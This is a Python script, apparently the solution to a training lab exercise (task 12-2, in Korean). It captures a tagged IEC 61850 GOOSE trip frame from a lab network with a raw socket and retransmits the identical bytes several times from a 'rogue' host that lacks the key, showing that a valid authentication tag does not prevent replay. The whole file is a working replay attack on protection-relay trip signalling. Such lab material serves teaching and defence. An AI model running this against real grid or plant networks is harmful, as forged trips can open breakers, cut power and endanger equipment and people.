"""과제 12-2 풀이: 태그가 붙은 트립 프레임 하나를 녹화하고, 그 바이트를 그대로 다시 보낸다.

키를 모르는 rogue에서 실행한다. 프레임을 고치지 않으므로 태그는 맞는 채로 남는다.
사용: python3 goose_replay.py record [--secs 30]
      python3 goose_replay.py replay [--count 5]
"""
import argparse, os, sys, socket, time
sys.path.insert(0, "/lab/labs/ch12")
from gooselib import *

ap = argparse.ArgumentParser()
ap.add_argument("mode", choices=["record", "replay"])
ap.add_argument("--secs", type=int, default=30)
ap.add_argument("--count", type=int, default=5)
ap.add_argument("--file", default="/captures/ch12/goose-replay.bin")
a = ap.parse_args()
ifc = iface_for("10.80.0."); s = raw_socket(ifc); s.settimeout(0.5)

if a.mode == "record":
    end = time.time() + a.secs
    while time.time() < end:
        try:
            fr = s.recv(2048)
        except socket.timeout:
            continue
        d = parse_frame(fr)
        if d and d.get("gocb") == GOCB and d.get("trip") and d["tag"]:
            os.makedirs(os.path.dirname(a.file), exist_ok=True)
            open(a.file, "wb").write(fr)
            print(f"[rogue] 녹화: stNum={d['st']} 트립={d['trip']} 태그 {d['tag'].hex()[:16]}… 보낸 MAC {d['src']}")
            break
    else:
        sys.exit("[rogue] 태그가 붙은 트립 프레임을 보지 못했다.")
else:
    if not os.path.exists(a.file):
        sys.exit("[rogue] 녹화한 프레임이 없다. record를 먼저 실행한다.")
    fr = open(a.file, "rb").read(); d = parse_frame(fr)
    for _ in range(a.count):
        s.send(fr)
        time.sleep(0.05)
    print(f"[rogue] 재전송 {a.count}번: stNum={d['st']} 트립={d['trip']} (태그는 녹화한 그대로)")
